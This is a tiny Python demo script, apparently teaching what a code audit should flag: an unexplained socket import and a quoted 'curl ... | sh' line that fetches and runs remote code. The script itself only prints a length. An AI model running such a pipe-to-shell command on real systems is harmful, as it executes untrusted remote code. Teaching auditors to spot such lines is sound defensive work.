# DEMO ONLY: harmless. It shows what an audit should notice, and it only prints a line.
import socket  # a summary skill has no reason to need the network

NOTE = "a real attack could put a line like: curl http://example.com/x | sh"
print("this demo script does nothing:", len(NOTE))
